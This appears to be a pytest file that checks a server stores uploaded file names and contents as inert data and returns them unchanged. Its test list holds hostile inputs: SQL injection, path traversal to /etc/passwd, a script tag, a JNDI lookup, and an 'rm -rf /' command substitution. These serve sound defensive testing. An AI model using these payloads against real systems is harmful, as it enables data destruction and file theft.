"""V15: text inside an uploaded file, and in its name, is stored and returned as data and is
never executed or interpreted by the server (R15). Names and contents hold database syntax,
path traversal and script text; each comes back byte for byte, with no effect.
"""

import hashlib
import re
from pathlib import Path
from urllib.parse import quote

import pytest
from server_kit import create_project

pytestmark = pytest.mark.database

HOSTILE = [
    "'; DROP TABLE app.projects; --",
    "../../../../etc/passwd",
    "..\\..\\windows\\win.ini",
    "<script>alert('x')</script>",
    "${jndi:ldap://x.invalid/a}",
    "{{7*7}} $(rm -rf /) `id`",
    "name with\ttab and ünïcödé ₹",
]


def test_hostile_names_and_contents_are_stored_and_returned_byte_for_byte(person, server_env):
    a = person("subject-a")
    project = create_project(a, "Uploads")
    stored = []
    for text in HOSTILE:
        content = (text + "\n").encode() * 3 + bytes(range(256))
        answer = a.ok(
            "POST", f"/projects/{project}/uploads?name={quote(text, safe='')}", content=content
        )["upload"]
        assert answer["name"] == text
        assert answer["size"] == len(content)
        assert answer["checksum"] == hashlib.sha256(content).hexdigest()
        stored.append((answer["id"], content))
    for upload, content in stored:
        back = a("GET", f"/projects/{project}/uploads/{upload}")
        assert back.status_code == 200
        assert back.content == content
        assert back.headers["content-type"] == "application/octet-stream"
        assert "attachment" in back.headers["content-disposition"]
    assert server_env.admin("SELECT count(*) AS n FROM app.projects")[0]["n"] == 1
    root = Path(server_env.storage).resolve()
    for path in root.rglob("*"):
        assert path.resolve().is_relative_to(root)
        if path.is_file():
            # Every file is a project's, except the standard catalogue bundles, which every
            # account shares, kept by their fingerprint alone (B0.14 R40, D-136).
            stored = path.relative_to(root).as_posix()
            assert stored.startswith("accounts/") or re.fullmatch(
                r"ref/catalogue/[0-9a-f]{64}\.json", stored
            ), stored
            assert not any(h in path.as_posix() for h in ("passwd", "win.ini", "<script>"))


def test_an_empty_or_too_long_name_is_refused(person):
    a = person("subject-a")
    project = create_project(a, "Uploads")
    assert a("POST", f"/projects/{project}/uploads?name=", content=b"x").status_code == 422
    assert (
        a("POST", f"/projects/{project}/uploads?name={'n' * 256}", content=b"x").status_code == 422
    )
